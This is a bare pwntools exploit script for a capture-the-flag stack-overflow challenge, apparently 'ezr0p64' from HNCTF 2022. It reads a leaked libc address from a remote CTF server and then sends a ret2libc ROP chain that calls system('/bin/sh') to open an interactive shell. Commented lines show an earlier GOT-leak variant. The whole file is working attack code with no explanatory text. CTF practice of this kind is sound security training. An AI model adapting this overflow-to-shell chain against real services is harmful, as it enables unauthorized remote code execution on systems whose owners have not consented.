from pwn import *
from LibcSearcher import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '21774')
elf = ELF('E:\ctf\pwn\[HNCTF 2022 Week1]ezr0p64\ezrop64\附件\ezrop64')
rop = ROP(elf)
libc = ELF('E:\ctf\pwn\[HNCTF 2022 Week1]ezr0p64\ezrop64\附件\libc.so.6')

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_ = 0x401186
pop_rdi = 0x4012a3
ret_ = 0x40101a

# payload = flat(b'a' * (0x100 + 8), p64(pop_rdi), p64(puts_got), p64(puts_plt), p64(main_))
# p.sendline(payload)

# puts_libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# print(hex(puts_libc))

# libc = LibcSearcher('puts', puts_libc) # libc.so.6
p.recvuntil(b'0x')
puts_libc = int(p.recv(12), 16)

libc_base = puts_libc - libc.sym['puts']
sys_libc = libc_base + libc.sym['system']
str_bin_sh_libc = libc_base + next(libc.search(b'/bin/sh'))

payload2 = flat(b'a' * (0x100 + 8), p64(ret_), p64(pop_rdi), p64(str_bin_sh_libc), p64(sys_libc))
p.sendline(payload2)
p.interactive()